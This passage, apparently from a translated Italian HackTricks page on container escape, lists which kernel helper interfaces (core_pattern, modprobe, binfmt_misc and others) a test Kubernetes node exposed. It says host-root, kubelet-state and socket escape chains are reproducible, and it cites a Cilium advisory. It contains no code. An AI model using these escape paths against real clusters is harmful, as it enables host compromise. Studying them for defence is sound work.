Lo stesso nodo esponeva `core_pattern`, `modprobe`, `binfmt_misc/register`, `kallsyms`, `kcore` e `config.gz`, ma non esponeva `uevent_helper`, le variabili EFI, le voci termiche o `sched_debug`. I trigger distruttivi del kernel non sono stati eseguiti. Ciò conferma che le catene basate su root dell’host, `/var`, stato di kubelet, socket e consumer dell’host sono riproducibili, mentre le tecniche helper di procfs/sysfs devono restare subordinate al kernel, alla modalità di mount, al percorso del payload e al trigger specifici.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [File e percorsi locali utilizzati da Kubelet](https://kubernetes.io/docs/reference/node/kubelet-files/)
- [2] [Il container cilium-agent può accedere all’host tramite il mount `hostPath`](https://github.com/cilium/cilium/security/advisories/GHSA-4hc4-pgfx-3mrx)

{{#include ../../../banners/hacktricks-training.md}}
